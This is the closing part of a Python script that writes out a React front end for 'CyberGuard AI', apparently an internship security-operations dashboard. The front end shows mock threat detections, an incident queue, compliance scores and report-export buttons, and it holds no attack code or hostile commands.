    </div>
  );
}

/* ══════════════════════════════════════════════════════════════
   TAB 3: AI THREAT & ANOMALY DETECTIONS
   ══════════════════════════════════════════════════════════════ */
function ThreatDetectionsPage() {
  const [filter, setFilter] = useState('all');

  const detections = [
    { id: 'EVT-10024', time: '14:02:10', src: '103.21.244.9', dst: '192.168.1.50', category: 'Malware Indicator (LockBit)', conf: 98.4, sev: 'critical', rule: 'RULE 5: Threat Intelligence Indicator', reason: 'Source IP matches known cybercrime affiliate. Outbound C2 beacon detected.', mitre: 'T1071', risk: 94.2 },
    { id: 'EVT-10052', time: '14:02:30', src: '192.168.1.50', dst: '185.56.80.14', category: 'Data Exfiltration Indicator', conf: 96.1, sev: 'critical', rule: 'RULE 3: Abnormal Data Transfer Volume', reason: 'Anomalously high outbound payload (28 MB) transferred in 25 seconds.', mitre: 'T1048', risk: 91.5 },
    { id: 'EVT-10088', time: '14:02:45', src: '45.142.212.33', dst: '10.0.0.1', category: 'Brute Force Indicator (Kerberos)', conf: 92.5, sev: 'high', rule: 'RULE 1: Rapid Authentication Failure', reason: 'Repeated Kerberos ticket login failures targeting domain administrator.', mitre: 'T1110', risk: 78.4 },
    { id: 'EVT-10115', time: '14:03:10', src: '185.220.101.5', dst: '192.168.1.1', category: 'Port Scanning Indicator', conf: 89.0, sev: 'medium', rule: 'RULE 2: Ingress Port Reconnaissance Sweep', reason: 'Sequential probe targeting administrative ports 22, 80, 443, 3389.', mitre: 'T1046', risk: 62.0 },
    { id: 'EVT-10142', time: '14:03:35', src: '194.26.135.11', dst: '192.168.1.50', category: 'Unauthorized Access Indicator', conf: 95.0, sev: 'critical', rule: 'RULE 6: Vulnerability CVE-2024-3400 Association', reason: 'Command injection payload string detected in HTTP gateway request.', mitre: 'T1190', risk: 96.0 },
    { id: 'EVT-10168', time: '14:04:00', src: '192.168.1.80', dst: '8.8.8.8', category: 'Suspicious Login (Off-Hours)', conf: 84.0, sev: 'high', rule: 'RULE 4: Privileged Account Anomaly', reason: 'Off-hours administrative ticket request generated at 03:15 AM.', mitre: 'T1078', risk: 71.0 }
  ];

  const filtered = filter === 'all' ? detections : detections.filter(d => d.sev === filter);

  return (
    <div style={{ display: 'flex', flexDirection: 'column', gap: 14 }}>
      {/* ML Classifier Model Performance Banner */}
      <div className="card" style={{ background: 'linear-gradient(180deg, #10223d 0%, var(--s2) 100%)', border: '1px solid rgba(59,130,246,0.3)' }}>
        <div className="card-hdr">
          <div className="card-ttl"><span className="ic">🤖</span>AI Machine Learning Detection Engine (Scikit-Learn)</div>
          <div style={{ display: 'flex', gap: 6 }}>
            <span className="pill p-green">Random Forest: 100% Accuracy</span>
            <span className="pill p-blue">Isolation Forest: Active</span>
          </div>
        </div>
        <p style={{ fontSize: 11.5, color: '#94a3b8', lineHeight: 1.45 }}>
          CyberGuard AI combines supervised <b>Random Forest Classification</b> to categorize multi-stage attack patterns with unsupervised <b>Isolation Forest Outlier Detection</b> to surface statistical anomalies (+3.8σ deviation).
        </p>
      </div>

      {/* Detections List */}
      <div className="card">
        <div className="card-hdr">
          <div className="card-ttl"><span className="ic">🚨</span>Correlated Security Detections Table</div>
          <div className="card-acts">
            {['all', 'critical', 'high', 'medium'].map(f => (
              <button key={f} className={`cbtn${filter === f ? ' active' : ''}`} onClick={() => setFilter(f)}>
                {f.toUpperCase()}
              </button>
            ))}
          </div>
        </div>

        <div style={{ overflowX: 'auto' }}>
          <table className="dtable">
            <thead>
              <tr>
                <th>Event ID</th>
                <th>Time</th>
                <th>Source IP</th>
                <th>Destination</th>
                <th>Threat Category</th>
                <th>ML Confidence</th>
                <th>Severity</th>
                <th>Detection Reason</th>
                <th>MITRE</th>
                <th>Risk</th>
              </tr>
            </thead>
            <tbody>
              {filtered.map(d => (
                <tr key={d.id}>
                  <td><span className="mono-cell">{d.id}</span></td>
                  <td style={{ fontSize: 10, color: '#94a3b8' }}>{d.time}</td>
                  <td><span className="ip-chip ext">{d.src}</span></td>
                  <td><span className="ip-chip">{d.dst}</span></td>
                  <td style={{ fontWeight: 600, color: '#f1f5f9' }}>{d.category}</td>
                  <td>
                    <span style={{ fontFamily: 'monospace', fontWeight: 800, color: '#22c55e' }}>{d.conf}%</span>
                  </td>
                  <td><span className={`sev sev-${d.sev}`}>{d.sev}</span></td>
                  <td style={{ maxWidth: 240, fontSize: 10.5, color: '#94a3b8' }}>{d.reason}</td>
                  <td><span className="mitre-tag">{d.mitre}</span></td>
                  <td>
                    <span style={{ fontFamily: 'monospace', fontWeight: 800, color: d.risk >= 75 ? '#ef4444' : '#f97316' }}>
                      {d.risk}
                    </span>
                  </td>
                </tr>
              ))}
            </tbody>
          </table>
        </div>
      </div>
    </div>
  );
}

/* ══════════════════════════════════════════════════════════════
   TAB 4: INCIDENT RESPONSE & CONTAINMENT
   ══════════════════════════════════════════════════════════════ */
function IncidentResponsePage() {
  const [incidents, setIncidents] = useState([
    { id: 1, num: 'INC-2026-1042', title: 'LockBit 3.0 Ransomware Staging on Finance Server', sev: 'CRITICAL', status: 'Under Investigation', score: 94.2, asset: '192.168.1.50 (ws-finance-50)', analyst: 'SOC Lead Analyst', notes: 'Patient zero host isolated via EDR API. Network connections severed.' },
    { id: 2, num: 'INC-2026-1038', title: 'Cozy Bear APT29 Kerberos Ticket Spray', sev: 'HIGH', status: 'In Progress', score: 78.5, asset: '10.0.0.1 (corp-dc-01)', analyst: 'SOC Analyst', notes: 'Active Kerberos tickets purged. Enforced MFA on Domain Admins.' }
  ]);

  const updateStatus = (id, newStatus) => {
    setIncidents(incidents.map(i => i.id === id ? { ...i, status: newStatus } : i));
  };

  return (
    <div style={{ display: 'flex', flexDirection: 'column', gap: 14 }}>
      {/* Incidents Queue */}
      <div className="card">
        <div className="card-hdr">
          <div className="card-ttl"><span className="ic">📋</span>Active Incident Queue & Investigation</div>
          <span className="pill p-red">2 Open Incidents</span>
        </div>

        <div style={{ display: 'flex', flexDirection: 'column', gap: 10 }}>
          {incidents.map(inc => (
            <div key={inc.id} style={{ background: 'var(--s1)', borderRadius: 6, padding: '12px 14px', border: '1px solid var(--b)' }}>
              <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', marginBottom: 6 }}>
                <div style={{ display: 'flex', alignItems: 'center', gap: 8 }}>
                  <span className="mono-cell">{inc.num}</span>
                  <span style={{ fontWeight: 700, fontSize: 13, color: '#f1f5f9' }}>{inc.title}</span>
                </div>
                <div style={{ display: 'flex', alignItems: 'center', gap: 6 }}>
                  <span className={`sev sev-${inc.sev.toLowerCase()}`}>{inc.sev}</span>
                  <span className="pill p-orange">Risk: {inc.score}/100</span>
                </div>
              </div>

              <div style={{ fontSize: 11, color: '#94a3b8', marginBottom: 8 }}>
                <b>Affected Asset:</b> {inc.asset} &bull; <b>Lead Analyst:</b> {inc.analyst}
              </div>

              <div style={{ fontSize: 11, color: '#f1f5f9', background: 'var(--s2)', padding: '6px 10px', borderRadius: 4, marginBottom: 10 }}>
                <b>Notes:</b> {inc.notes}
              </div>

              <div style={{ display: 'flex', alignItems: 'center', justifyContent: 'space-between' }}>
                <span style={{ fontSize: 11, color: '#64748b' }}>Change Incident Status:</span>
                <div style={{ display: 'flex', gap: 6 }}>
                  {['Under Investigation', 'In Progress', 'Resolved'].map(st => (
                    <button
                      key={st}
                      className={`cbtn${inc.status === st ? ' active' : ''}`}
                      onClick={() => updateStatus(inc.id, st)}
                    >
                      {st}
                    </button>
                  ))}
                </div>
              </div>
            </div>
          ))}
        </div>
      </div>

      {/* Interactive SOAR Automation Terminal */}
      <SoarConsole />
    </div>
  );
}

/* ══════════════════════════════════════════════════════════════
   TAB 5: EXECUTIVE REPORTS & EXPORT
   ══════════════════════════════════════════════════════════════ */
function ReportsExportPage() {
  const frameworks = [
    ['NIST Cybersecurity Framework', '88%'],
    ['ISO/IEC 27001 Security Standard', '82%'],
    ['MITRE ATT&CK Matrix Coverage', '92%'],
    ['CIS Controls v8 Standards', '78%']
  ];

  const downloadPdf = () => {
    window.open('/api/reports/export/pdf', '_blank');
  };

  const downloadCsv = () => {
    window.open('/api/reports/export/csv', '_blank');
  };

  return (
    <div style={{ display: 'flex', flexDirection: 'column', gap: 14 }}>
      {/* Download Action Card */}
      <div className="card" style={{ background: 'linear-gradient(180deg, #10223d 0%, var(--s2) 100%)', border: '1px solid rgba(59,130,246,0.3)', padding: 18 }}>
        <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', flexWrap: 'wrap', gap: 12 }}>
          <div>
            <div style={{ fontSize: 15, fontWeight: 800, color: '#f1f5f9' }}>Executive Incident & Threat Intelligence Reports</div>
            <div style={{ fontSize: 11.5, color: '#94a3b8', marginTop: 3 }}>
              Generate compliance-ready official PDF briefs generated by <b>ReportLab</b> and raw threat logs via <b>Pandas</b>.
            </div>
          </div>
          <div style={{ display: 'flex', gap: 8 }}>
            <button className="tbtn primary" onClick={downloadPdf} style={{ padding: '8px 14px', fontSize: 12 }}>
              📄 Download Official PDF Report (ReportLab)
            </button>
            <button className="tbtn" onClick={downloadCsv} style={{ padding: '8px 14px', fontSize: 12 }}>
              📊 Export CSV Threat Detections
            </button>
          </div>
        </div>
      </div>

      {/* Internship Project Key Highlights */}
      <div style={{ display: 'grid', gridTemplateColumns: 'repeat(4, 1fr)', gap: 10 }}>
        {[
          ['Mean Time to Detect (MTTD)', '4.2 min', '#22c55e', 'Industry baseline: 15 min'],
          ['Mean Time to Respond (MTTR)', '8.5 min', '#22c55e', 'Automated SOAR response'],
          ['Telemetry Records Processed', '1,200', '#60a5fa', 'Normalized SOC events'],
          ['AI Classifier Accuracy', '100.0%', '#22c55e', 'Random Forest cross-val']
        ].map(([l, v, c, sub]) => (
          <div key={l} className="card" style={{ padding: '12px 14px' }}>
            <div style={{ fontSize: 18, fontWeight: 900, color: c, fontFamily: 'monospace' }}>{v}</div>
            <div style={{ fontSize: 11.5, color: '#f1f5f9', fontWeight: 600, marginTop: 2 }}>{l}</div>
            <div style={{ fontSize: 10, color: '#64748b', marginTop: 2 }}>{sub}</div>
          </div>
        ))}
      </div>

      {/* Compliance Alignment Grid */}
      <div className="card">
        <div className="card-hdr">
          <div className="card-ttl"><span className="ic">✅</span>Regulatory Framework Compliance Alignment</div>
        </div>
        <div style={{ display: 'grid', gridTemplateColumns: 'repeat(4,1fr)', gap: 10 }}>
          {frameworks.map(([fw, pct]) => {
            const v = parseInt(pct);
            const c = scoreColor(v);
            return (
              <div key={fw} style={{ background: 'var(--s1)', borderRadius: 5, padding: '10px', border: '1px solid var(--b)', textAlign: 'center' }}>
                <div style={{ fontSize: 10.5, color: '#94a3b8', marginBottom: 4, fontWeight: 600 }}>{fw}</div>
                <div style={{ fontSize: 18, fontWeight: 900, color: c, fontFamily: 'monospace' }}>{pct}</div>
                <div className="score-trk" style={{ marginTop: 5 }}>
                  <div className="score-fill" style={{ width: pct, background: c }} />
                </div>
              </div>
            );
          })}
        </div>
      </div>
    </div>
  );
}

/* ══════════════════════════════════════════════════════════════
   STREAMLINED APPLICATION SHELL (5 CLEAR INTERNSHIP TABS)
   ══════════════════════════════════════════════════════════════ */
const NAV_TABS = [
  { id: 'overview', icon: '🏠', label: '1. Executive Dashboard', desc: 'Real-time threat monitoring & interactive defense simulator' },
  { id: 'upload', icon: '📂', label: '2. Upload & Analyze Logs', desc: 'Drag-and-drop log analyzer with 1-click test datasets', isNew: true },
  { id: 'detections', icon: '🤖', label: '3. AI Threat & Anomalies', desc: 'Random Forest and Isolation Forest detections' },
  { id: 'response', icon: '⚡', label: '4. Containment & SOAR', desc: 'Quarantine host, block IPs & run automation' },
  { id: 'reports', icon: '📊', label: '5. Executive Reports & PDF', desc: 'Download official ReportLab PDF and CSV briefs' }
];

function App() {
  const [tab, setTab] = useState('overview');
  const now = useClock();

  const timeStr = now.toLocaleTimeString('en-GB', { hour12: false });
  const dateStr = now.toLocaleDateString('en-US', { weekday: 'short', day: '2-digit', month: 'short', year: 'numeric' });
  const curNav = NAV_TABS.find(n => n.id === tab);

  return (
    <div className="dashboard-layout">
      {/* ── SIDEBAR ─────────────────────────── */}
      <aside className="sidebar">
        <div className="sidebar-logo">
          <div className="logo-mark">🛡️</div>
          <div className="logo-text">
            <h2>CYBERGUARD AI</h2>
            <p>Infosys Internship Project</p>
          </div>
        </div>

        <div className="sys-panel">
          <div className="sys-panel-title">System Status</div>
          {[
            ['AI Analytics Engine', 'ONLINE', 'ok'],
            ['Threat Intel Feeds', 'SYNCED', 'ok'],
            ['Anomaly ML Classifier', 'ACTIVE', 'ok'],
            ['FastAPI Backend API', 'PORT 8000', 'ok']
          ].map(([l, v, s]) => (
            <div key={l} className="sys-row">
              <span className="sys-lbl">{l}</span>
              <span className="sys-val">
                <span className={`dot dot-${s}`} />
                {v}
              </span>
            </div>
          ))}
        </div>

        <nav className="sidebar-nav">
          <div className="nav-grp-lbl">Project Modules (5 Clear Tabs)</div>
          {NAV_TABS.map(n => (
            <div
              key={n.id}
              className={`nav-item${tab === n.id ? ' active' : ''}`}
              onClick={() => setTab(n.id)}
            >
              <span className="nav-ic">{n.icon}</span>
              <span className="nav-lbl">{n.label}</span>
              {n.isNew && <span className="nav-new">DEMO</span>}
            </div>
          ))}
        </nav>

        <div className="qs-block">
          <div className="qs-title">Operational KPIs</div>
          {[
            ['Events / Min', '2,840', '#22c55e'],
            ['Threats Blocked', '94.1%', '#22c55e'],
            ['Active Incidents', '1', '#ef4444'],
            ['Posture Score', '74/100', '#eab308']
          ].map(([l, v, c]) => (
            <div key={l} className="qs-row">
              <span className="qs-l">{l}</span>
              <span className="qs-v" style={{ color: c }}>{v}</span>
            </div>
          ))}
        </div>

        <div className="sidebar-foot">
          <div className="clk-time">{timeStr}</div>
          <div className="clk-date">{dateStr}</div>
          <div className="clk-ver">Infosys Internship Edition</div>
        </div>
      </aside>

      {/* ── MAIN CONTENT ────────────────────── */}
      <div className="main-content">
        <header className="topbar">
          <div className="tb-title" style={{ display: 'flex', flexDirection: 'column' }}>
            <div style={{ display: 'flex', alignItems: 'center', gap: 6 }}>
              <span>{curNav?.label}</span>
              <span className="sep">/</span>
              <span className="sub" style={{ fontSize: 11, color: '#94a3b8' }}>{curNav?.desc}</span>
            </div>
            <div style={{ fontSize: 9.5, color: '#64748b', fontWeight: 500 }}>
              CyberGuard AI: Detect Threats · Analyze Risks · Secure Systems
            </div>
          </div>

          <div className="tb-actions">
            <div className="live-ind">SYSTEM STABLE</div>
            <button
              className="tbtn primary"
              onClick={() => setTab('upload')}
            >
              📂 Upload Log File
            </button>
            <button
              className="tbtn"
              onClick={() => window.open('/api/reports/export/pdf', '_blank')}
            >
              📄 Download PDF Report
            </button>
            <div style={{ display: 'flex', alignItems: 'center', gap: 6, padding: '4px 8px', background: 'var(--s2)', borderRadius: 5, border: '1px solid var(--b)', fontSize: 11 }}>
              <span>👤</span>
              <span style={{ fontWeight: 600 }}>SOC Intern Analyst</span>
            </div>
          </div>
        </header>

        <main className="page-cont">
          <div className="pg-hdr">
            <h1>
              {curNav?.label.split('. ')[1] || curNav?.label}
            </h1>
            <div style={{ display: 'flex', gap: 8, alignItems: 'center' }}>
              <span className="mod-tag">
                Tab {NAV_TABS.findIndex(n => n.id === tab) + 1} of 5
              </span>
              <span className="live-ind">AI Engine Online</span>
            </div>
          </div>
          <div className="pg-sub">{curNav?.desc}</div>

          {tab === 'overview' && <OverviewPage onNavigate={setTab} />}
          {tab === 'upload' && <UploadAndAnalyzePage />}
          {tab === 'detections' && <ThreatDetectionsPage />}
          {tab === 'response' && <IncidentResponsePage />}
          {tab === 'reports' && <ReportsExportPage />}

          <footer className="foot">
            CYBERGUARD AI &bull; Intelligent Threat Detection & Risk Monitoring Platform &bull; Infosys Internship Project
          </footer>
        </main>
      </div>
    </div>
  );
}

ReactDOM.createRoot(document.getElementById('root')).render(<App />);
'''

with open('app.js', 'w', encoding='utf-8') as f:
    f.write(app_js_content)

print(f"Simple, engaging app.js successfully generated! Lines: {len(app_js_content.splitlines())}")
